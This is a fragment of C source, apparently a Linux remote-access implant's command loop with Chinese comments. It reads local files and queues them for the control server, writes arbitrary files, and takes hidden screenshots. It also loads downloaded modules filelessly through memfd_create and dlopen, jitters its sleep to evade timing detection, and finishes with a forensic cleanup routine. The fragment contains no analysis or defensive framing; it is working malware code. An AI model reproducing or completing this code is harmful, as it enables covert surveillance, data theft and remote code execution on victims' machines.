                                    if (sz > 0 && sz < 1024*1024*10) { /* 10MB max */
                                        uint8_t *fb = (uint8_t*)malloc((size_t)sz);
                                        if (fb) {
                                            fread(fb, 1, (size_t)sz, fp);
                                            /* 加密排队: 服务端解码得文件内容 */
                                            _rq_enqueue(sk, fb, (size_t)sz);
                                            free(fb);
                                        }
                                    }
                                    fclose(fp);
                                }
                                free(path);
                            }
                            break;
                        }
                        case MSG_FILE_UL: {
                            char *path = _kv_get(kv, "path");
                            char *data = _kv_get(kv, "data");
                            if (path && data) {
                                /* data 是 base64 编码, 此处简化: 直接当路径存 */
                                /* 完整实现需 b64dec → fopen wb */
                                FILE *fp = fopen(path, "wb");
                                if (fp) { fwrite(data, 1, strlen(data), fp); fclose(fp); }
                                free(path); free(data);
                            }
                            break;
                        }
                        case MSG_SCREEN: {
                            /* Linux: 尝试 import → 文件 → 加密排队
                             * 同样走异步执行, 截图命令超时/失败不阻塞主循环 */
                            int sr = _exec_submit(
                                "import -window root /tmp/.scr.png 2>/dev/null && cat /tmp/.scr.png",
                                sk);
                            if (sr != EXEC_OK) _exec_report(sk, sr);
                            break;
                        }
                        case MSG_SLEEP: {
                            char *sec = _kv_get(kv, "sec");
                            if (sec) {
                                int s = atoi(sec);
                                if (s >= 30 && s <= 86400) g_lp = s;
                                free(sec);
                            }
                            break;
                        }
                        case MSG_MODULE: {
                            /* 动态模块加载: dlopen memfd 中的 .so */
                            char *mod_data = _kv_get(kv, "data");
                            if (mod_data) {
                                size_t mlen = 0;
                                uint8_t *mbin = _b64dec(mod_data, &mlen);
                                free(mod_data);
                                if (mbin && mlen > 64) {
#ifdef PLAT_LINUX
                                    int mf = (int)syscall(SYS_memfd_create,
                                        ".mod", MFD_CLOEXEC);
                                    if (mf >= 0) {
                                        /* 循环写: 处理部分写入和信号中断 */
                                        ssize_t w = 0, woff = 0;
                                        while (woff < (ssize_t)mlen) {
                                            w = write(mf, mbin + woff, mlen - woff);
                                            if (w <= 0) break;
                                            woff += w;
                                        }
                                        if (woff != (ssize_t)mlen) { close(mf); free(mbin); break; }
                                        lseek(mf, 0, SEEK_SET);
                                        char mpath[64];
                                        snprintf(mpath, sizeof(mpath),
                                            "/proc/self/fd/%d", mf);
                                        void *dh = dlopen(mpath,
                                            RTLD_NOW | RTLD_GLOBAL);
                                        if (dh) {
                                            /* 调用模块的 run() 入口 */
                                            void (*run)(void) =
                                                (void(*)(void))dlsym(dh,"run");
                                            if (run) run();
                                        }
                                        close(mf);
                                    }
#endif
                                }
                                free(mbin);
                            }
                            break;
                        }
                        case MSG_SOCKS: {
                            /* SOCKS5 代理数据中继 — 简化: 不做完整代理,
                               仅作为数据管道转发标记 */
                            /* 完整实现需在独立线程中运行 SOCKS5 server */
                            break;
                        }
                        case MSG_EXIT: g_run = 0; break;
                        }
                        free(kv);
                    }
                }
                free(pt);
            }
        }
        free(resp);

        /* 微小间隔防完美计时 */
        _stealth_usleep((useconds_t)(100000 + rand() % 900000));
    }

    /* ── J. 清理 ── */
    if (tls) _tls_disconnect(tls);
    if (fd != SOCK_INV) sc_close(fd);
    _forensic_cleanse();
    return 0;
}
